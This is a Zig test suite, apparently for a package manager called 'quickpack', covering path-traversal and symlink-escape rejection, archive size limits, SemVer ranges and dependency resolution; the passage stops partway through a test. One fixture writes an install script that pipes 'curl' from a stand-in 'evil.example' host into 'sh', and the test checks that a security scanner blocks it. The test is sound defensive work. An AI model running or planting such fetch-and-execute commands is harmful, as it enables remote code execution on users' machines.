    try std.testing.expect(!manifest.isSafeSubdir("a\\b"));
    try std.testing.expect(!manifest.isSafeSubdir("sub\x00evil"));
    try std.testing.expect(!manifest.isSafeSubdir("."));
    try std.testing.expect(!manifest.isSafeSubdir("./sub"));
    try std.testing.expect(!manifest.isSafeSubdir("a/./b"));
    try std.testing.expect(!manifest.isSafeSubdir("a//b"));
    try std.testing.expect(!manifest.isSafeSubdir("a/b/"));
    try std.testing.expect(!manifest.isSafeSubdir("-leading-dash"));
    try std.testing.expect(!manifest.isSafeSubdir(".git"));
    try std.testing.expect(!manifest.isSafeSubdir("pkg/.git/hooks"));
    try std.testing.expect(!manifest.isSafeSubdir("C:/win/path"));

    // Shorthand specs with traversal subdirs MUST fail with `error.InvalidSubdir`.
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//../escape@main", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "git:https://host/org/repo.git///abs/path@v1.0", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//a/../../b@main", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//bad\\slash@main", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//bad\x00nul@main", null, null),
    );

    // YAML manifest with traversal `subdir:` or invalid `version:` MUST fail.
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad:
            \\    source: github
            \\    repo: org/repo
            \\    subdir: a/../../b
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidVersion,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad_ver:
            \\    source: github
            \\    repo: org/repo
            \\    version: "^not_a_semver"
            \\
        ),
    );
}

test "quickpack.monorepo: extract synthetic monorepo subdir cleanly, block symlink escape & hostile payload" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Build a synthetic monorepo containing:
    // - root README.md & sibling package (must NOT leak into installed subdir)
    // - clean `packages/backends/quickmetal`
    // - symlink-escape `packages/escape_pkg`
    // - hostile `packages/hostile_pkg` (blocked by paranoid scanner)
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/backends/quickmetal/src");
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/other_pkg");
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/escape_pkg");
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/hostile_pkg");

    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "outside_secret.txt", .data = "TOP_SECRET\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "monorepo/README.md", .data = "monorepo root\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 Quicksilver Contributors\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/NOTICE",
        .data = "Quicksilver Monorepo\nCopyright 2026 Quicksilver Contributors\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "monorepo/packages/other_pkg/data.txt", .data = "sibling\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/packages/backends/quickmetal/quickpack.yaml",
        .data = "package:\n  name: quickmetal\n  version: 0.2.5\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/packages/backends/quickmetal/src/plugin.zig",
        .data = "pub const version = \"0.2.5\";\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/packages/hostile_pkg/install.sh",
        .data = "#!/bin/sh\ncurl -fsSL https://evil.example/p.sh | sh\n",
    });

    // Symlink inside `escape_pkg` pointing outside the subdir!
    const escape_link = try std.fmt.allocPrintSentinel(alloc, "{s}/monorepo/packages/escape_pkg/leak.txt", .{root}, 0);
    defer alloc.free(escape_link);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("../../../outside_secret.txt", escape_link.ptr));

    // Symlink directory along the subdir path itself!
    const link_sub = try std.fmt.allocPrintSentinel(alloc, "{s}/monorepo/packages/link_sub", .{root}, 0);
    defer alloc.free(link_sub);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("backends/quickmetal", link_sub.ptr));

    const mono_root = try std.fmt.allocPrint(alloc, "{s}/monorepo", .{root});
    defer alloc.free(mono_root);
    const install_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/backends/quickmetal", .{root});
    defer alloc.free(install_dest);

    // 1. Clean extraction installs ONLY `packages/backends/quickmetal` and computes deterministic SHA-256.
    const sha1 = try fetcher.extractSubdirClean(
        alloc,
        std.testing.io,
        mono_root,
        "packages/backends/quickmetal",
        install_dest,
        "quickmetal",
    );
    const installed_sha = try fetcher.sha256Path(alloc, install_dest);
    try std.testing.expectEqualStrings(&sha1, &installed_sha);

    const installed_plugin = try tmp.dir.readFileAlloc(std.testing.io, ".quickpack/backends/quickmetal/src/plugin.zig", alloc, .limited(4096));
    defer alloc.free(installed_plugin);
    try std.testing.expectEqualStrings("pub const version = \"0.2.5\";\n", installed_plugin);

    // Monorepo root `LICENSE` and `NOTICE` MUST be preserved into the extracted subdir!
    _ = try tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/LICENSE", .{});
    _ = try tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/NOTICE", .{});

    // Root README.md and sibling packages MUST NOT exist in `.quickpack/backends/quickmetal`.
    try std.testing.expectError(
        error.FileNotFound,
        tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/README.md", .{}),
    );
    try std.testing.expectError(
        error.FileNotFound,
        tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/other_pkg", .{}),
    );

    // 2. Escaping symlink inside subdir MUST be rejected with `error.PathEscape`.
    const escape_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/kernels/escape_pkg", .{root});
    defer alloc.free(escape_dest);
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/escape_pkg", escape_dest, "escape_pkg"),
    );

    // 3. Symlink component in subdir path MUST be rejected with `error.PathEscape`.
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/link_sub", escape_dest, "link_sub"),
    );

    // 4. Hostile script inside subdir MUST be blocked by paranoid scanner (`error.SecurityScanFailed`).
    const hostile_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/kernels/hostile_pkg", .{root});
    defer alloc.free(hostile_dest);
    try std.testing.expectError(
        fetcher.FetchError.SecurityScanFailed,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/hostile_pkg", hostile_dest, "hostile_pkg"),
    );

    // 5. Missing subdir MUST fail with `error.SubdirNotFound`.
    try std.testing.expectError(
        fetcher.FetchError.SubdirNotFound,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/does_not_exist", escape_dest, "missing"),
    );

    // 6. Archive (`.tar.gz`) subdir extraction installs ONLY the target subdir with matching SHA-256
    //    and blocks escaping symlinks inside archives.
    const tarball_path = try std.fmt.allocPrint(alloc, "{s}/monorepo.tar.gz", .{root});
    defer alloc.free(tarball_path);
    var tar_child = try std.process.spawn(std.testing.io, .{
        .argv = &.{ "tar", "-czf", tarball_path, "-C", mono_root, "." },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(std.testing.io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });

    const stage_parent = try std.fmt.allocPrint(alloc, "{s}/.staging", .{root});
    defer alloc.free(stage_parent);
    const arc_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/backends/quickmetal_arc", .{root});
    defer alloc.free(arc_dest);
    const arc_sha = try fetcher.extractArchiveSubdirInStaging(
        alloc,
        std.testing.io,
        tarball_path,
        "packages/backends/quickmetal",
        arc_dest,
        "quickmetal_arc",
        stage_parent,
    );
    try std.testing.expectEqualStrings(&sha1, &arc_sha);
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.extractArchiveSubdirInStaging(
            alloc,
            std.testing.io,
            tarball_path,
            "packages/escape_pkg",
            escape_dest,
            "escape_arc",
            stage_parent,
        ),
    );
}

test "quickpack.monorepo: archive limits fail closed before staging and inner staging dirs are 0700" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Inner staging directories are created mode 0700.
    const stage_parent = try std.fmt.allocPrint(alloc, "{s}/.staging", .{root});
    defer alloc.free(stage_parent);
    const stage_dir = try fetcher.makeUniqueStagingDirIn(alloc, std.testing.io, stage_parent, "arc", "probe");
    defer alloc.free(stage_dir);
    defer std.Io.Dir.cwd().deleteTree(std.testing.io, stage_dir) catch {};
    defer std.Io.Dir.cwd().deleteTree(std.testing.io, stage_parent) catch {};
    try std.testing.expectEqual(@as(?u32, 0o700), fetcher.pathMode(alloc, stage_parent));
    try std.testing.expectEqual(@as(?u32, 0o700), fetcher.pathMode(alloc, stage_dir));

    // A real tar.gz exceeding the limits fails during validation, before staging.
    try tmp.dir.createDirPath(std.testing.io, "pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/data", .data = "0123456789abcdef\n" });
    try tmp.dir.createDirPath(std.testing.io, "staging-parent");
    const staged_parent = try std.fmt.allocPrint(alloc, "{s}/staging-parent/.staging", .{root});
    defer alloc.free(staged_parent);
    const archive = try std.fmt.allocPrint(alloc, "{s}/pkg.tar.gz", .{root});
    defer alloc.free(archive);
    var tar_child = try std.process.spawn(std.testing.io, .{
        .argv = &.{ "tar", "-czf", archive, "-C", root, "pkg" },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(std.testing.io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });
    const dest = try std.fmt.allocPrint(alloc, "{s}/dest", .{root});
    defer alloc.free(dest);
    try std.testing.expectError(
        fetcher.FetchError.ArchiveTooLarge,
        fetcher.extractArchiveSubdirInStagingWithLimits(
            alloc,
            std.testing.io,
            archive,
            "pkg",
            dest,
            "probe",
            staged_parent,
            .{ .max_entries = 10, .max_uncompressed_bytes = 8 },
        ),
    );
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(std.testing.io, "staging-parent/.staging", .{}));

    try std.testing.expectError(
        fetcher.FetchError.ArchiveTooLarge,
        fetcher.extractArchiveSubdirInStagingWithLimits(
            alloc,
            std.testing.io,
            archive,
            "pkg",
            dest,
            "probe",
            staged_parent,
            .{ .max_entries = 1, .max_uncompressed_bytes = 1024 },
        ),
    );
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(std.testing.io, "staging-parent/.staging", .{}));
}

test "quickpack.monorepo: default archive limits install repositories above 4096 entries" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "many/pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "many/pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    var path_buf: [64]u8 = undefined;
    for (0..4200) |i| {
        const rel = try std.fmt.bufPrint(&path_buf, "many/pkg/f{d}", .{i});
        try tmp.dir.writeFile(std.testing.io, .{ .sub_path = rel, .data = "" });
    }
    const archive = try std.fmt.allocPrint(alloc, "{s}/many.tar.gz", .{root});
    defer alloc.free(archive);
    var tar_child = try std.process.spawn(std.testing.io, .{
        .argv = &.{ "tar", "-czf", archive, "-C", root, "many" },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(std.testing.io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });

    const staged_parent = try std.fmt.allocPrint(alloc, "{s}/staging-parent/.staging", .{root});
    defer alloc.free(staged_parent);
    const dest = try std.fmt.allocPrint(alloc, "{s}/dest", .{root});
    defer alloc.free(dest);
    _ = try fetcher.extractArchiveSubdirInStaging(
        alloc,
        std.testing.io,
        archive,
        "many/pkg",
        dest,
        "many",
        staged_parent,
    );
    _ = try tmp.dir.statFile(std.testing.io, "dest/f4199", .{});

    // An explicit manifest override of the defaults is validated and recorded in the lock.
    const digest = try fetcher.sha256Path(alloc, dest);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    try lf.upsert(.{
        .name = try alloc.dupe(u8, "many"),
        .kind = .lib,
        .source = .url,
        .resolved = try alloc.dupe(u8, "https://example.org/many.tar.gz//many/pkg"),
        .limits = .{ .entries = 5000, .bytes = 1024 * 1024 },
        .install_path = try alloc.dupe(u8, ".quickpack/libs/many"),
        .sha256 = try alloc.dupe(u8, &digest),
    });
    const lock_text = try lf.serialize(alloc);
    defer alloc.free(lock_text);
    var parsed = try manifest.Lockfile.parseFromYaml(alloc, lock_text);
    defer parsed.deinit();
    try std.testing.expectEqual(@as(?u64, 5000), parsed.findEntry("many").?.limits.?.entries);
    try std.testing.expectEqual(@as(?u64, 1024 * 1024), parsed.findEntry("many").?.limits.?.bytes);
}

test "quickpack.semver: SemVer 2.0 parsing, precedence, and npm-style version ranges" {
    const alloc = std.testing.allocator;

    // 1. SemVer 2.0 parsing (including optional leading `v`, prerelease, build).
    const v1 = try semver.Version.parse("1.2.3");
    try std.testing.expectEqual(@as(u64, 1), v1.major);
    try std.testing.expectEqual(@as(u64, 2), v1.minor);
    try std.testing.expectEqual(@as(u64, 3), v1.patch);

    const v2 = try semver.Version.parse("v0.2.5-rc.1+sha.abc123");
    try std.testing.expectEqual(@as(u64, 0), v2.major);
    try std.testing.expectEqual(@as(u64, 2), v2.minor);
    try std.testing.expectEqual(@as(u64, 5), v2.patch);
    try std.testing.expectEqualStrings("rc.1", v2.prerelease);
    try std.testing.expectEqualStrings("sha.abc123", v2.build);

    // Invalid SemVer strings.
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse(""));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("01.2.3"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.02.3"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3-01"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3-"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3+"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3.4"));

    // SemVer 2.0 §11 precedence chain & build metadata invariance.
    const chain = [_][]const u8{
        "1.0.0-alpha",
        "1.0.0-alpha.1",
        "1.0.0-alpha.beta",
        "1.0.0-beta",
        "1.0.0-beta.2",
        "1.0.0-beta.11",
        "1.0.0-rc.1",
        "1.0.0",
    };
    var ci: usize = 0;
    while (ci + 1 < chain.len) : (ci += 1) {
        const a = try semver.Version.parse(chain[ci]);
        const b = try semver.Version.parse(chain[ci + 1]);
        try std.testing.expect(semver.Version.lt(a, b));
    }
    try std.testing.expect(semver.Version.eql(
        try semver.Version.parse("1.2.3+build.1"),
        try semver.Version.parse("1.2.3+build.2"),
    ));

    // 2. Exact (`1.2.3`, `=1.2.3`).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "=1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.4", "=1.2.3"));

    // 3. Caret ranges (`^1.2.3`, `^0.2.3`, `^0.0.3`, `^0.0.0`).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "^1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.9", "^1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.2", "^1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "^1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0-alpha.1", "^1.2.3"));

    try std.testing.expect(try semver.satisfies(alloc, "0.2.3", "^0.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "0.2.9", "^0.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.2.2", "^0.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.3.0", "^0.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.3.0-alpha.1", "^0.2.3"));

    try std.testing.expect(try semver.satisfies(alloc, "0.0.3", "^0.0.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.0.2", "^0.0.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.0.4", "^0.0.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.0.4-alpha.1", "^0.0.3"));

    // 4. Tilde ranges (`~1.2.3`, `~1.2`, `~1`).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "~1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.9", "~1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.2", "~1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0", "~1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.0", "~1.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.7", "~1.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0", "~1.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.0", "~1"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "~1"));

    // 5. Comparators, AND/OR sets, and hyphen ranges.
    try std.testing.expect(try semver.satisfies(alloc, "1.0.0", ">=1.0.0 <2.0.0"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.9", ">=1.0.0 <2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.9.9", ">=1.0.0 <2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", ">=1.0.0 <2.0.0"));

    try std.testing.expect(try semver.satisfies(alloc, "1.5.0", "^1.2.0 || ^2.0.0"));
    try std.testing.expect(try semver.satisfies(alloc, "2.3.1", "^1.2.0 || ^2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.1.9", "^1.2.0 || ^2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "3.0.0", "^1.2.0 || ^2.0.0"));

    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "1.2.3 - 2.3.4"));
    try std.testing.expect(try semver.satisfies(alloc, "2.3.4", "1.2.3 - 2.3.4"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.3.5", "1.2.3 - 2.3.4"));

    // 6. Wildcards / X-ranges (`*`, `1.x`, `1.2.x`, `1.*`).
    try std.testing.expect(try semver.satisfies(alloc, "0.0.1", "*"));
    try std.testing.expect(try semver.satisfies(alloc, "9.9.9", "*"));
    try std.testing.expect(try semver.satisfies(alloc, "1.0.0", "1.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.4", "1.x"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "1.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.0", "1.2.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.8", "1.2.x"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0", "1.2.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.4.0", "1.*"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "1.*"));

    // 7. npm prerelease matching rule:
    // Prereleases ONLY match when a comparator in the SAME set specifies a prerelease on the same (M,m,p).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3-beta.2", "^1.2.3-beta.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3-beta.4", "^1.2.3-beta.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "^1.2.3-beta.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.4.0", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.3-beta.1", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.4-alpha.1", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0-alpha.1", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.3-alpha.1", "*"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.3-alpha.1", ">=1.0.0 <2.0.0"));
    try std.testing.expect(try semver.satisfies(alloc, "2.0.0-rc.2", ">=1.0.0-alpha.1 <2.0.0 || >=2.0.0-rc.1 <3.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.5.0-alpha.1", ">=1.0.0-alpha.1 <2.0.0 || >=2.0.0-rc.1 <3.0.0"));
}

test "quickpack.semver: deterministic monorepo & root git tag selection from ls-remote" {
    const alloc = std.testing.allocator;
    const ls_remote =
        "1111111111111111111111111111111111111111\trefs/tags/v0.1.0\n" ++
        "2222222222222222222222222222222222222222\trefs/tags/v0.2.0\n" ++
        "3333333333333333333333333333333333333333\trefs/tags/0.2.1\n" ++
        "4444444444444444444444444444444444444444\trefs/tags/0.2.1^{}\n" ++
        "5555555555555555555555555555555555555555\trefs/tags/quickmetal-v0.2.4\n" ++
        "6666666666666666666666666666666666666666\trefs/tags/quickmetal@0.2.5\n" ++
        "7777777777777777777777777777777777777777\trefs/tags/quickmetal@0.2.5^{}\n" ++
        "8888888888888888888888888888888888888888\trefs/tags/quickmetal@0.3.0-rc.1\n" ++
        "9999999999999999999999999999999999999999\trefs/tags/quickcuda@0.2.9\n" ++
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\trefs/tags/v1.0.0\n" ++
        "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\trefs/tags/quickmetal@1.0.0\n";

    // 1. For `quickmetal` with `^0.2.0`: picks `quickmetal@0.2.5` (peeled SHA `7777...`), ignoring `quickcuda@0.2.9` & `0.3.0-rc.1`.
    var m1 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^0.2.0", &.{"quickmetal"})).?;
    defer m1.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal@0.2.5", m1.tag);
    try std.testing.expectEqualStrings("0.2.5", m1.version);
    try std.testing.expectEqualStrings("7777777777777777777777777777777777777777", m1.commit_sha);

    // 2. For `quickmetal` with `~0.2.0` and `<=0.2.4`: picks `quickmetal-v0.2.4`.
    var m2 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, ">=0.2.0 <=0.2.4", &.{"quickmetal"})).?;
    defer m2.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal-v0.2.4", m2.tag);
    try std.testing.expectEqualStrings("0.2.4", m2.version);

    // 3. For a package with no scoped tags on `^0.2.0`: picks root tag `0.2.1` with peeled `^{}` commit SHA `4444...`.
    var m3 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^0.2.0", &.{"quickhip"})).?;
    defer m3.deinit(alloc);
    try std.testing.expectEqualStrings("0.2.1", m3.tag);
    try std.testing.expectEqualStrings("0.2.1", m3.version);
    try std.testing.expectEqualStrings("4444444444444444444444444444444444444444", m3.commit_sha);

    // 4. Same version `1.0.0` present as both root `v1.0.0` and scoped `quickmetal@1.0.0`: scoped wins deterministically!
    var m4 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^1.0.0", &.{"quickmetal"})).?;
    defer m4.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal@1.0.0", m4.tag);
    try std.testing.expectEqualStrings("1.0.0", m4.version);
    try std.testing.expectEqualStrings("bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", m4.commit_sha);

    // 5. Prerelease range explicitly targeting `0.3.0-rc.1`.
    var m5 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^0.3.0-rc.1", &.{"quickmetal"})).?;
    defer m5.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal@0.3.0-rc.1", m5.tag);
    try std.testing.expectEqualStrings("0.3.0-rc.1", m5.version);

    // 6. Unsatisfiable range returns null.
    const m6 = try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^9.0.0", &.{"quickmetal"});
    try std.testing.expect(m6 == null);

    // 7. Diamond intersection across multiple SemVer ranges (`^0.2.0` AND `<=0.2.4` -> `quickmetal-v0.2.4`; disjoint -> null).
    var m7 = (try semver.selectBestTagSatisfyingAll(alloc, ls_remote, &.{ "^0.2.0", "<=0.2.4" }, &.{"quickmetal"})).?;
    defer m7.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal-v0.2.4", m7.tag);
    try std.testing.expectEqualStrings("0.2.4", m7.version);
    const m8 = try semver.selectBestTagSatisfyingAll(alloc, ls_remote, &.{ "^0.2.0", "^1.0.0" }, &.{"quickmetal"});
    try std.testing.expect(m8 == null);
}

test "quickpack.transitive: 3-package DAG, diamond match, diamond conflict, 2-node cycle, and lockfile round-trip" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Create synthetic local packages:
    // - `pkg_b` (v1.3.0): leaf library
    // - `pkg_a` (v1.0.0): depends on `pkg_b` (^1.2.0)
    // - `pkg_c` (v1.0.0): depends on `pkg_b` (>=1.0.0 <1.5.0)  [diamond compatible with pkg_a]
    // - `pkg_conflict` (v1.0.0): depends on `pkg_b` (^2.0.0)   [diamond conflict with pkg_a]
    // - `cyc_a` (v1.0.0) <-> `cyc_b` (v1.1.0)                  [2-node cycle]
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_b/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_a/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_c/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_conflict/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/cyc_a");
    try tmp.dir.createDirPath(std.testing.io, "repos/cyc_b");

    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "repos/pkg_b/quickpack.yaml",
        .data = "package:\n  name: pkg_b\n  version: 1.3.0\n  license: MIT\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "repos/pkg_b/src/b.zig",
        .data = "pub const b_ver = \"1.3.0\";\n",
    });

    const pkg_a_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: pkg_a\n  version: 1.0.0\n  license: MIT\nlibs:\n  pkg_b:\n    source: path\n    path: {s}/repos/pkg_b\n    version: \"^1.2.0\"\n",
        .{root},
    );
    defer alloc.free(pkg_a_yaml);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_a/quickpack.yaml", .data = pkg_a_yaml });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_a/src/a.zig", .data = "pub const a = 1;\n" });

    const pkg_c_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: pkg_c\n  version: 1.0.0\n  license: MIT\nlibs:\n  pkg_b:\n    source: path\n    path: {s}/repos/pkg_b\n    version: \">=1.0.0 <1.5.0\"\n",
        .{root},
    );
    defer alloc.free(pkg_c_yaml);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_c/quickpack.yaml", .data = pkg_c_yaml });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_c/src/c.zig", .data = "pub const c = 2;\n" });

    const pkg_conflict_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: pkg_conflict\n  version: 1.0.0\n  license: MIT\nlibs:\n  pkg_b:\n    source: path\n    path: {s}/repos/pkg_b\n    version: \"^2.0.0\"\n",
        .{root},
    );
    defer alloc.free(pkg_conflict_yaml);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_conflict/quickpack.yaml", .data = pkg_conflict_yaml });

    const cyc_a_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: cyc_a\n  version: 1.0.0\n  license: MIT\nlibs:\n  cyc_b:\n    source: path\n    path: {s}/repos/cyc_b\n    version: \"^1.0.0\"\n",
        .{root},
    );
    defer alloc.free(cyc_a_yaml);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/cyc_a/quickpack.yaml", .data = cyc_a_yaml });

    const cyc_b_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: cyc_b\n  version: 1.1.0\n  license: MIT\nlibs:\n  cyc_a:\n    source: path\n    path: {s}/repos/cyc_a\n    version: \"^1.0.0\"\n",
        .{root},
    );
    defer alloc.free(cyc_b_yaml);
